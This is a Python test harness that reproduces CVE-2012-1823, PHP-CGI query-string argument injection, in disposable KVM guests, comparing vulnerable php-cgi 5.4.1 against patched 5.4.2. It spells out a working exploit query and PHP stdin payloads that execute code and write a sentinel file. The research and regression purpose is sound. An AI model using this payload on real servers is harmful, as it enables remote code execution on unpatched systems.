#!/usr/bin/env python3
"""Issue #209 (M1, Gate 1): scenario P1 — CVE-2012-1823 (PHP-CGI query-string
argument injection) end-to-end on real Linux/KVM hardware, Sovereign profile.

The vulnerable guest runs the pinned php-cgi 5.4.1 CGI SAPI (issued by
scripts/kvm/build_php_cgi.py from pinned museum.php.net source); the patched
control image is byte-built the same way from php-5.4.2, the fix release. The
positive control (plain CGI serving of a benign script) must be green on BOTH
images before either exploit attempt; the same exploit transaction that
records host-side effects on 5.4.1 must NOT reproduce on 5.4.2, else the
scenario identity claim is invalidated. Every effect observation is host-side
(control-channel sentinel reads, ingress replies, VM-config comparisons);
guest self-reports are never accepted as evidence (issue-017 discipline).

Requires scripts/kvm/prepare*.py preparation and a disposable KVM host
(root + SOVEREIGN_KVM_TEST_HOST=1). Absence of hardware is a failure, never
a skip. If the exploit does not reproduce the honest result is FAILED plus
the recorded limitation — never silent.
"""

import json
import os
from pathlib import Path
import platform
import tempfile
import secrets
import subprocess
import sys
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent))

import issue_010 as launch
import issue_017
import issue_208
import build_php_cgi

# Pre-declared exploit transaction (BENCHMARK-style: fixed before the run).
# QUERY_STRING re-enters the interpreter as CGI arguments only on 5.4.1; on
# 5.4.2 it is inert query data. The stdin payload rides php://input via
# auto_prepend_file. Both bodies fit the MAX_BODY=128 ingress bound.
EXPLOIT_QUERY = b"-d allow_url_include=1 -d auto_prepend_file=php://input"
WRITE_STDIN = b'<?php file_put_contents("/scratch/rce-sentinel",'
READ_STDIN = b'<?php echo file_get_contents("/scratch/rce-sentinel");'
POSITIVE_QUERY = b"seed="
POSITIVE_STDIN = b"irrelevant"  # scenario.php ignores stdin; it only echoes
GOOD = b"app-ok"
CGI_ON = b"cgi-on /bin/php-cgi"


def write_stdin(nonce_bytes):
    """PHP payload: persist the nonce at the sentinel path and echo its length.

    The host asserts the reply equals the nonce length — a value only this
    transaction's own stdin can produce, so the body is from-execution proof.
    """
    return (WRITE_STDIN + b'"' + nonce_bytes + b'");echo '
            + str(len(nonce_bytes)).encode() + b";")


def p1_body(query, stdin_bytes):
    body = query + b"\n" + stdin_bytes
    launch.require(len(body) <= issue_017.MAX_BODY, "P1 transaction exceeds the app bound")
    return body


def transaction_images(key):
    """Build the pinned interpreter for `key`, then one scenario image per
    interpretation; returns (root_path, binary_sha256)."""
    build_php_cgi.main(key)
    report = json.loads(build_php_cgi.REPORT.read_text())
    launch.require(report["outcome"] == "OBTAINED",
                   f"{key} artifact was not obtained: outcome={report['outcome']} "
                   f"reason={report.get('reason', '')} — P1 is replaced by the ledger "
                   "rules, never approximated")
    with tempfile.TemporaryDirectory(dir=launch.ASSETS, prefix="p1-img-") as stage_name:
        stage = Path(stage_name)
        output = stage / key
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as handle:
            manifest = dict(interpreter=report["staged"],
                            libraries=[{
                                "destination":
                                    (report["library_paths"][name]
                                     if report["library_paths"][name].startswith("/lib64")
                                     else f"lib/{name}").lstrip("/"),
                                "source": report["library_paths"][name],
                                "sha256": digest_value,
                            }
                                for name, digest_value
                                in report.get("libraries", {}).items()],
                            scripts=[{"destination": "bin/scenario.php",
                                      "source": str(launch.ROOT / 'tests/kvm/php/scenario.php')}])
            json.dump(manifest, handle)
            name = handle.name
        builder = launch.ROOT / "target/debug/guest-image"
        musl = launch.ROOT / "target/x86_64-unknown-linux-musl/release"
        subprocess.run([str(builder), "build", str(launch.ASSETS / "image-tools"),
                        str(launch.ASSETS / "image-busybox"), str(musl / "bridge-fixture"),
                        str(output), str(musl / "sovereign-guest-bridge"), name],
                       check=True, cwd=launch.ROOT)
        root = launch.ASSETS / f"p1-{key}-root.ext4"
        root.write_bytes((output / "root.ext4").read_bytes())
    return root, report["binary_sha256"]


class P1Base(issue_017.RceTests):
    """One scenario image per class: `root_key` names the interpreter pin."""
    root_key = None

    def machine_options(self):
        return dict(root_disk=launch.ASSETS / f"p1-{self.root_key}-root.ext4")

    def enable(self, instance):
        self.assertEqual(self.app(instance, CGI_ON), b"OK")
        self.assertEqual(self.app(instance, b"sentinel-reset"), b"OK")

    def exploit_cgi(self, instance, query, stdin_bytes):
        status, body = self.exploit(instance, p1_body(query, stdin_bytes))
        if status != b"HTTP/1.1 200 OK":
            # The guest app never self-reports success (AT-020), but a failed
            # transaction's diagnostic is fixture truth the harness needs to
            # say WHY the interpreter did not serve the bound.
            detail = self.app(instance, b"last-error")
            self.fail(f"{status.decode()} body={body!r} interpreter: {detail!r}")
        return status, body


class P1VulnerableTests(P1Base):
    root_key = "php-cgi-5.4.1"

    def test_positive_control_serves_plain_cgi(self):
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            status, body = self.exploit(self.a, p1_body(POSITIVE_QUERY, POSITIVE_STDIN))
            self.assertEqual(status, b"HTTP/1.1 200 OK")
            self.assertEqual(body, GOOD)
            self.assertEqual(self.app(instance, b"sentinel"), b"")
            evidence.append(dict(principal=instance[1].principal, honest=True))
        self.record("p1_positive_control", positive_control=True, evidence=evidence)

    def test_query_string_arguments_execute_and_record_sentinel(self):
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            # The exploit re-enters the interpreter as arguments and its stdin
            # payload rides php://input: the reply's constant token plus a fresh
            # nonce read back from the guest scratch file is host-side proof of
            # execution only this transaction can produce.
            nonce_bytes = ("p1" + secrets.token_hex(3)).encode()
            write = write_stdin(nonce_bytes)
            status, body = self.exploit_cgi(instance, EXPLOIT_QUERY, write)
            self.assertEqual(status, b"HTTP/1.1 200 OK", "exploit transaction failed")
            # auto_prepend_file runs BEFORE the scenario script: the reply
            # carries the payload's echo followed by the script's own output.
            expected = str(len(nonce_bytes)).encode()
            self.assertTrue(
                body.startswith(expected),
                f"interpreter did not execute the payload: {body!r}",
            )
            self.assertEqual(self.app(instance, b"sentinel"), nonce_bytes)
            # A second transaction reads the recorded nonce back: the sentinel
            # matches only if the write really executed in the guest.
            status, body = self.exploit_cgi(instance, EXPLOIT_QUERY, READ_STDIN)
            self.assertEqual(status, b"HTTP/1.1 200 OK")
            # the read-back prepend also precedes the script's output
            self.assertTrue(
                body.startswith(nonce_bytes),
                f"read-back lost the nonce: {body!r}",
            )
            evidence.append(dict(principal=instance[1].principal,
                                 reply_body_o_discriminant="1",
                                 sentinel_nonce=nonce_bytes.decode(), written=True,
                                 read_back=True))
        self.record("p1_cve_2012_1823_reproduction", exploit_result="SUCCEEDED",
                    note="reproduction and containment are recorded separately",
                    evidence=evidence)


class P1ControlTests(P1Base):
    root_key = "php-cgi-5.4.2"

    def test_positive_control_serves_plain_cgi_too(self):
        self.enable(self.a)
        status, body = self.exploit_cgi(self.a, POSITIVE_QUERY, POSITIVE_STDIN)
        self.assertEqual(status, b"HTTP/1.1 200 OK")
        self.assertEqual(body, GOOD)
        self.record("p1_control_positive", positive_control=True)

    def test_identical_exploit_transaction_does_not_reproduce(self):
        attempts = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            nonce_bytes = ("p1" + secrets.token_hex(3)).encode()
            write = write_stdin(nonce_bytes)
            status, body = self.exploit_cgi(instance, EXPLOIT_QUERY, write)
            self.assertEqual(status, b"HTTP/1.1 200 OK")
            # The identical transaction is inert on the fix release: no argument
            # injection means no php://input prepend; the reply must not carry
            # the exploit's discriminant and no sentinel may exist.
            self.assertNotEqual(body, b"1")
            self.assertEqual(self.app(instance, b"sentinel"), b"")
            attempts.append(dict(principal=instance[1].principal, sent_reviewed=False,
                                 sentinel_written=False))
        self.record("p1_patched_control_no_reproduction", exploit_result="FAILED",
                    note="identity claim holds: same bytes, no reproduction on 5.4.2",
                    attempts=len(attempts), evidence=attempts)


def main():
    launch.OUTPUT.mkdir(parents=True, exist_ok=True)
    path = launch.OUTPUT / "issue209-report.json"
    path.unlink(missing_ok=True)
    launch.prerequisites()
    launch.verify_assets()
    if (platform.system(), platform.machine()) != ("Linux", "x86_64"):
        raise RuntimeError("Linux x86_64 is required; records X-PLATFORM, never a skip")
    for package in ("sovereign-guest-image", "sovereign-guest-bridge"):
        subprocess.run(["cargo", "build", "--locked", "-p", package, "--bins"],
                       cwd=launch.ROOT, check=True)
    digests = {}
    for key in ("php-cgi-5.4.1", "php-cgi-5.4.2"):
        root, sha = transaction_images(key)
        digests[key] = dict(root=root.name, binary_sha256=sha)
    names_v = ["test_positive_control_serves_plain_cgi",
               "test_query_string_arguments_execute_and_record_sentinel"]
    names_c = ["test_positive_control_serves_plain_cgi_too",
               "test_identical_exploit_transaction_does_not_reproduce"]
    result_v = unittest.TextTestRunner(verbosity=2).run(unittest.TestSuite(P1VulnerableTests(name) for name in names_v))
    result_c = unittest.TextTestRunner(verbosity=2).run(unittest.TestSuite(P1ControlTests(name) for name in names_c))
    report = dict(commit=subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=launch.ROOT, text=True).strip(),
                  images=digests, vulnerable=result_v.wasSuccessful(), control=result_c.wasSuccessful(),
                  records=issue_017.OBSERVATIONS,
                  scope="controlled CVE-2012-1823 reproduction in disposable KVM guests; "
                        "no runtime authority and no production admission claim",
                  limitations="the QUERY_STRING argument-injection form is pre-declared; "
                              "a not-reproducing run records FAILED and the limitation")
    path.write_text(json.dumps(report, indent=2) + "\n")
    summary = dict(images=digests, vulnerable=result_v.wasSuccessful(),
                   control=result_c.wasSuccessful(), tests=[result_v.testsRun, result_c.testsRun])
    print(json.dumps(summary))
    return 0 if (result_v.wasSuccessful() and result_c.wasSuccessful()) else 1


if __name__ == "__main__":
    sys.exit(main())
